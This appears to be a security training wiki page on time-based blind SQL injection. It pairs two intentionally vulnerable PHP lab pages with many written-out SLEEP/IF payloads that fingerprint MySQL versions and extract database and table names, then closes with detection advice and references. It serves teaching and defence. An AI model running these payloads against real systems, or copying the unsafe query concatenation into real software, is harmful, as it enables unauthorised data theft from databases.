#  Time-based Blind SQL Injection

## blind-injection-time-based.php

```bash
blind-injection-time-based.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>Blind Injection Time based</title>
</head>
<body>

  <div style=" margin-top:70px;color:#FFF; font-size:23px; text-align:center">
      <h1><span class="style4">Blind Injection Time based</span> <br>
      <font size="3" color="#666666">

        <?php

          // Check if 'id' parameter exists in URL
          if (isset($_GET['id'])) {

            // VULNERABILITY: Direct assignment of user input without sanitization
            // Attacker can inject time-based SQL payloads
            $id = $_GET['id'];

            // VULNERABILITY: User input directly concatenated into SQL query
            // No prepared statements or parameterized queries used
            // Example attack: ?id=1' AND SLEEP(5)-- -
            $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

            // Query display commented out (doesn't show SQL to user)
            //echo $query . "</br>";

            // Execute the vulnerable query
            // TIME-BASED BLIND SQL INJECTION EXPLOITATION POINT:
            // Unlike boolean-based, query results are NOT checked or displayed
            // This makes it perfect for time-based attacks where:
            // - Attacker injects SLEEP() or other delay functions
            // - If condition is TRUE: page response is delayed
            // - If condition is FALSE: page responds immediately
            //
            // Example payloads:
            // ?id=1' AND IF(LENGTH(DATABASE())=9, SLEEP(5), 0)-- -
            // ?id=1' AND IF(ASCII(SUBSTR(DATABASE(),1,1))=97, SLEEP(5), 0)-- -
            //
            // By measuring response time, attacker extracts data bit by bit
            $result = mysqli_query($connection, $query);


          }

          // CRITICAL: This message ALWAYS displays regardless of query result
          // This is what makes TIME-BASED injection necessary:
          // - No boolean logic based on query success/failure
          // - Same output whether query returns data or not
          // - Same output whether SQL is valid or invalid
          // - Only observable difference is RESPONSE TIME
          //
          // Attacker uses timing differences to infer information:
          // - Fast response (0.1s) = condition was FALSE
          // - Delayed response (5+ seconds) = condition was TRUE
          echo '<font color= "#0000ff">';
          echo "Wel Come to Armour Infosec";
          echo "<br>";

        ?>



           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

- These URLs demonstrate exploitation via time delays using the `SLEEP()` function combined with conditional tests embedded into the vulnerable `id` parameter.

### Basic Payload Attempts to Test Injection Point

- Terminate query and test boundaries with various quotes and characters:

```bash
id=1'
```

```bash
id=1"
```

```bash
id=1')
```

```bash
id=1' --+
```

- Experiment with always true/false conditions:

> Always TRUE

```bash
id=1' AND 1 --+
```

> Always FALSE

```bash
id=1' AND 0 --+
```


#### Time Delay Injection (SLEEP) to Detect Vulnerability

- Inject a `SLEEP` command to delay response:

```bash
id=1' AND (select sleep(10)) --+
```

- Conditional sleep based on MySQL version:

```bash
id=1' AND (select if((select version()) like "8%", sleep(10), null)) --+
```

- Conditional sleep based on current database name length:

```bash
id=1' AND (select if((select length(database())) = 7, sleep(10), null)) --+
```

```bash
id=1' AND (select if((select length(database())) = 9, sleep(10), null)) --+
```

- Conditional sleep based on the first character of the database name:

```bash
id=1' AND (select if(substr(database(),1,1) = 's', sleep(10), null)) --+
```

```bash
id=1' AND (select if(substr(database(),1,1) = 'a', sleep(10), null)) --+
```

- Conditional sleep checking if full database name matches:

```bash
id=1' AND (select if((select database()) = "sqli_db", sleep(10), null)) --+
```

```bash
id=1' AND (select if((select database()) = "armour_db1", sleep(10), null)) --+
```


#### Extracting Table Names Character-by-Character

- Check first character of the first table name in the current database:

```bash
id=1' AND (select if((select substr(table_name,1,1) from information_schema.tables where table_schema=database() limit 0,1) = 'u', sleep(10), null)) --+
```

```bash
id=1' AND (select if((select substr(table_name,2,1) from information_schema.tables where table_schema=database() limit 0,1) = 's', sleep(10), null)) --+
```

- Check the full name of the first table:

```bash
id=1' AND (select if((select table_name from information_schema.tables where table_schema=database() limit 0,1) = 'users', sleep(10), null)) --+
```

- Check the full name of the second table:

```bash
id=1' AND (select if((select table_name from information_schema.tables where table_schema=database() limit 1,1) = 'course', sleep(10), null)) --+
```


#### Explanation of Attack Technique

- These payloads leverage the SQL `IF()` function combined with `SLEEP()` to cause delays only when a condition is true.
- The attacker sends these requests and measures the time taken for responses.
- A delayed response (e.g., 10 seconds) reveals the condition evaluated to true.
- A prompt response indicates the condition was false.
- By iterating on these tests, the attacker extracts sensitive info one bit or character at a time.


#### Summary

- Time-based Blind SQL Injection is useful when application consistently returns the same output regardless of query result.
- Behavioral timing differences become the only side channel to infer secrets.
- Automated tools can speed up this tedious manual iterative testing.
- Use of parameterized queries and input sanitization prevents such injection.

## blind-injection-time-based-post.php

```bash
vim blind-injection-time-based-post.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>Blind Injection Boolean Type</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">Blind Injection</span> <br>
      <font size="3" color="#666666">

    <!-- HTML form submitting data via POST method -->
    <!-- POST method hides injection payloads from URL -->
    <!-- But does NOT prevent SQL injection attacks -->
    <form action="blind-injection-time-based-post.php" method="POST">

        User ID Search: <input type="text" name="id" value="" /> <br />
        <input type="submit" name="submit" value="Search" />

    </form>

        <?php

          // Check if 'id' parameter was submitted via POST
          if (isset($_POST['id'])) {

            // VULNERABILITY: Direct assignment of POST data without sanitization
            // Attacker can inject time-based SQL payloads using tools like Burp Suite or curl
            // Example malicious input: 1' AND SLEEP(10)-- -
            $id = $_POST['id'];

            // VULNERABILITY: User input directly concatenated into SQL query
            // No prepared statements or parameterized queries used
            // This allows SQL injection through POST data
            $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

            // Query display is commented out (good for production)
            // But this doesn't fix the underlying vulnerability
            //echo $query . "</br>";

            // Execute the vulnerable query
            $result = mysqli_query($connection, $query);

            // Query results are fetched but NOT displayed or used
            // The while loop runs but outputs nothing
            // This makes it a TIME-BASED blind SQL injection scenario
            while ($row = mysqli_fetch_assoc($result)) {
                // EMPTY LOOP - no output generated from query results
                // This is intentional to demonstrate time-based injection

            }


          }

          // CRITICAL: This message ALWAYS displays regardless of:
          // - Whether form was submitted
          // - Whether query succeeded or failed
          // - Whether query returned data or not
          // - Whether SQL syntax was valid or invalid
          //
          // TIME-BASED BLIND SQL INJECTION EXPLOITATION POINT:
          // Since output is always the same, attacker must use timing differences:
          // - Inject: 1' AND IF(condition, SLEEP(10), 0)-- -
          // - If condition is TRUE: response delayed by 10 seconds
          // - If condition is FALSE: response returns immediately
          // - By measuring response times, attacker extracts data bit by bit
          echo '<font color= "#0000ff">';
          echo "Wel Come to Armour Infosec";
          echo "<br>";

        ?>



           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

### Query Terminators and Comment Syntax

```bash
1' --
```

```bash
1' #
```

> These terminate the current query string and comment out any trailing characters, allowing injected SQL to execute independently.


#### Boolean Conditions Always True / False (using comments)

- Always True

```bash
1' AND 1 #
```

- Always False

```bash
1' AND 0 #
```

> These are simple checks to verify if injection is possible.

#### Simple Time Delay Injection Payloads

```bash
1' AND (select sleep(10)) #
```

```bash
1' AND (select sleep(10)) --
```


> These cause the database to delay the response by 10 seconds, confirming vulnerability.


#### Conditional Time Delay Based on Version

```bash
1' AND (select if((select version()) like "8%", sleep(10), null)) --
```

```bash
1' AND (select if((select version()) like "5%", sleep(10), null)) --
```

> These delay response only if the MySQL version matches the specified pattern, allowing attacker to fingerprint database version.


#### Conditional Time Delay Based on Database Name

```bash
1' AND (select if((select database()) = "sqli_db", sleep(10), null)) --
```

```bash
1' AND (select if((select database()) = "armour_db", sleep(10), null)) #
```

> Conditionally delay response if the current database name matches "armour_db" — helps enumerate database names.


#### How This Attack Works

1. The attacker injects these payloads into vulnerable inputs.
2. The SQL server delays the response if the condition is true.
3. By measuring whether the response is delayed, the attacker infers information:
   - Database version
   - Database name  
   - Existence of certain values or structures


#### Notes on Syntax

- `--`, `#` are SQL comment delimiters.

- `IF(condition, sleep(seconds), null)` delays conditionally.

- Use of `LIKE`, `=`, `OR` helps craft different checks.

- Combining injection with application input fields (like email) widens attack surface.

## Detection

Time-based injection is the noisiest technique in the family from a defender's point of view, because the attacker's oracle is **deliberately making your database slow**, and slowness is something you already measure.

- **Query duration outliers — the decisive signal.** `SLEEP(5)`, `BENCHMARK()`, `pg_sleep()`, `WAITFOR DELAY` and `dbms_pipe.receive_message` all produce query durations far outside normal distribution. Enable the slow-query log with a low threshold and alert on it. A read query taking exactly five or ten seconds, repeatedly, has no legitimate cause.

- **Round-number response times at the HTTP tier.** Even without database instrumentation, the signature is visible in access logs: response times clustering at exact multiples of a delay, from one source, against one endpoint. Real latency is noisy and continuous; injected latency is quantised.

- **The sleep functions themselves in the query log.** `SLEEP`, `BENCHMARK`, `pg_sleep`, `WAITFOR`, `dbms_lock.sleep`. An application never calls these. Where query logging is available this is an exact-match rule with essentially no false positives.

- **Volume plus latency together.** Extraction still needs one request per bit, so this shares the volume signature of [[Boolean-based-Blind-SQL-Injection]] — but each request is *slow*. Many slow requests to one parameter from one source is the combination, and it is stronger than either signal alone.

- **Connection-pool pressure and concurrency alarms.** Sustained deliberate delays hold connections open, so the operational symptom often arrives before the security alert: pool exhaustion, rising queue depth, timeouts elsewhere in the application. Treat an unexplained pool-exhaustion incident as a possible injection, not only a capacity problem.

- **Statement timeouts firing.** If you set a server-side statement timeout — and you should — injected sleeps trip it. Those timeout events are a clean, low-volume feed to alert on.

> [!warning]
> **The detection that also mitigates.** A server-side statement timeout shorter than the attacker's delay both breaks the oracle and generates the alert. It is the rare control that degrades the attack and reports it in the same action — and unlike WAF signatures, it cannot be evaded by encoding the payload.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [PortSwigger Web Security Academy — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP — Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL Reference Manual — `SLEEP()`](https://dev.mysql.com/doc/refman/8.4/en/miscellaneous-functions.html#function_sleep)
- [PostgreSQL Documentation — `pg_sleep()`](https://www.postgresql.org/docs/current/functions-datetime.html)
- [Microsoft Learn — `WAITFOR` (Transact-SQL)](https://learn.microsoft.com/en-us/sql/t-sql/language-elements/waitfor-transact-sql)

---

## Related
- [[Blind-SQL-Injection]] — parent blind concept
- [[Boolean-based-Blind-SQL-Injection]] — sibling boolean technique
- [[SQL-Commands-Used-in-Blind-SQL-Injection]] — SLEEP/delay commands
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — alternative when blind slow
- [[Sqlmap]] — automate time-based extraction
